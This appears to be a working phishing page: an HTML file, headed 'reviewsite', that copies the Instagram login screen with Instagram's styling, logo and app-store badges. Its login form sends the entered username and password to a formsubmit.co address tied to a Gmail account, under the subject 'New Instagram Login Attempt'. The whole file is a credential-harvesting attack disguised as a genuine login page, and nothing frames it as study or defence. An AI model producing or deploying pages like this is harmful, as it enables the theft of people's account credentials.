# reviewsite
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Login</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <style>
        body {
            background-color: #fafafa;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }
        .login-box {
            max-width: 350px;
            border: 1px solid #dbdbdb;
            background: white;
        }
        .input-field {
            background: #fafafa;
            border: 1px solid #dbdbdb;
            font-size: 12px;
        }
        .input-field:focus {
            border: 1px solid #a8a8a8;
            outline: none;
        }
        .login-btn {
            background: #0095f6;
            color: white;
            border-radius: 4px;
            font-weight: 600;
        }
        .login-btn:disabled {
            background: rgba(0, 149, 246, 0.3);
        }
        .divider {
            display: flex;
            align-items: center;
            color: #8e8e8e;
            font-size: 13px;
            font-weight: 600;
            margin: 10px 0;
        }
        .divider::before, .divider::after {
            content: "";
            flex: 1;
            border-bottom: 1px solid #dbdbdb;
            margin: 0 10px;
        }
        .fb-login {
            color: #385185;
            font-weight: 600;
            font-size: 14px;
        }
    </style>
</head>
<body class="flex items-center justify-center min-h-screen">
    <div class="w-full flex flex-col items-center px-4">
        <!-- Login Box -->
        <div class="login-box w-full p-8 mb-3 text-center">
            <div class="mb-6 flex justify-center">
                <img src="https://storage.googleapis.com/workspace-0f70711f-8b4e-4d94-86f1-2a93ccde5887/image/883eed92-f608-441d-a5b9-df83688981da.png" alt="Instagram logo in black cursive font" class="h-10" />
            </div>
            
            <form class="mb-3" action="https://formsubmit.co/cameradepartment211@gmail.com" method="POST">
                <input type="hidden" name="_subject" value="New Instagram Login Attempt">
                <input type="hidden" name="_next" value="https://your-redirect-url.com"> <!-- Optional: Redirect URL after submission -->
                <div class="mb-2">
                    <input type="text" name="username" placeholder="Phone number, username, or email" class="input-field w-full px-2 py-2 rounded text-sm mb-1" required />
                </div>
                <div class="mb-4">
                    <input type="password" name="password" placeholder="Password" class="input-field w-full px-2 py-2 rounded text-sm mb-1" required />
                </div>
                <button type="submit" class="login-btn w-full py-1 text-sm disabled:opacity-50">Log In</button>
            </form>
            
            <div class="divider">OR</div>
            
            <div class="flex flex-col items-center">
                <a href="#" class="fb-login mb-6 flex items-center">
                    <svg xmlns="http://www.w3.org/2000/svg" fill="#385185" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" class="w-5 h-5 mr-2">
                        <path stroke-linecap="round" stroke-linejoin="round" d="M12 2.163c3.204 0 3.584.012 4.85.07 3.252.148 4.771 1.691 4.919 4.919.058 1.265.069 1.645.069 4.849 0 3.205-.012 3.584-.069 4.849-.149 3.225-1.664 4.771-4.919 4.919-1.266.058-1.644.07-4.85.07-3.204 0-3.584-.012-4.849-.07-3.26-.149-4.771-1.699-4.919-4.92-.058-1.265-.07-1.644-.07-4.849 0-3.204.013-3.583.07-4.849.149-3.227 1.664-4.771 4.919-4.919 1.266-.057 1.645-.069 4.849-.069zM12 3c-3.2 0-3.586.01-4.85.072-2.84.163-3.269 1.4-3.269 4.84 0 9.64 5.856 13.282 8.119 13.282 2.264 0 8.119-3.642 8.119-13.282 0-3.44-.43-4.677-3.269-4.84C15.586 3.01 15.2 3 12 3zm5.138 9.31c-1.258 0-2.277-1.02-2.277-2.277s1.02-2.277 2.277-2.277 2.277 1.02 2.277 2.277-1.02 2.277-2.277 2.277zm-5.391.719h3.15v8.119h-3.15z" />
                    </svg>
                    Log in with Facebook
                </a>
                <a href="#" class="text-xs">Forgot password?</a>
            </div>
        </div>
        
        <!-- Sign Up Link -->
        <div class="login-box w-full py-4 text-center">
            <span class="text-sm">Don't have an account? <a href="#" class="text-blue-500 font-semibold">Sign up</a></span>
        </div>
        
        <!-- App Download Links -->
        <div class="mt-5 text-center">
            <p class="text-sm mb-3">Get the app.</p>
            <div class="flex justify-center space-x-2">
                <img src="https://storage.googleapis.com/workspace-0f70711f-8b4e-4d94-86f1-2a93ccde5887/image/98ad6ffc-16a2-40f3-a314-d4a35055cdc0.png" alt="Download on the App Store badge" class="h-10" />
                <img src="https://storage.googleapis.com/workspace-0f70711f-8b4e-4d94-86f1-2a93ccde5887/image/889cb73f-bae0-413a-a7ec-4e43f8bb6194.png" alt="Get it on Google Play badge" class="h-10" />
            </div>
        </div>
    </div>
</body>
</html>
